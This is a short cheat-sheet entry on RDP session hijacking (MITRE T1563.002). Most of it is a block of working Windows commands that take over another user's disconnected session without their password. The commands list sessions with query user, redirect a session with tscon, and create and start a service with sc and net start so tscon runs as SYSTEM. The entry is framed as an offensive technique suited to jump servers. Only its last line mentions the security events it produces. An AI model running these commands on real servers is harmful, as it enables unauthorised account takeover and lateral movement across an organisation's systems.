# RDP Session Hijacking

If you have SYSTEM on a terminal server, you can hijack disconnected RDP
sessions without knowing the session owner's password.

```powershell
# List active sessions
query user

# Hijack a disconnected session (requires SYSTEM context)
# Session ID 2, redirect to your console session
tscon 2 /dest:console

# Create a service to run tscon as SYSTEM
sc create sesshijack binpath= "cmd.exe /k tscon 2 /dest:console"
net start sesshijack
```

This technique (T1563.002) is powerful on jump servers where administrators
leave sessions disconnected. It produces event 4778 (session reconnected)
and 4779 (session disconnected).

---
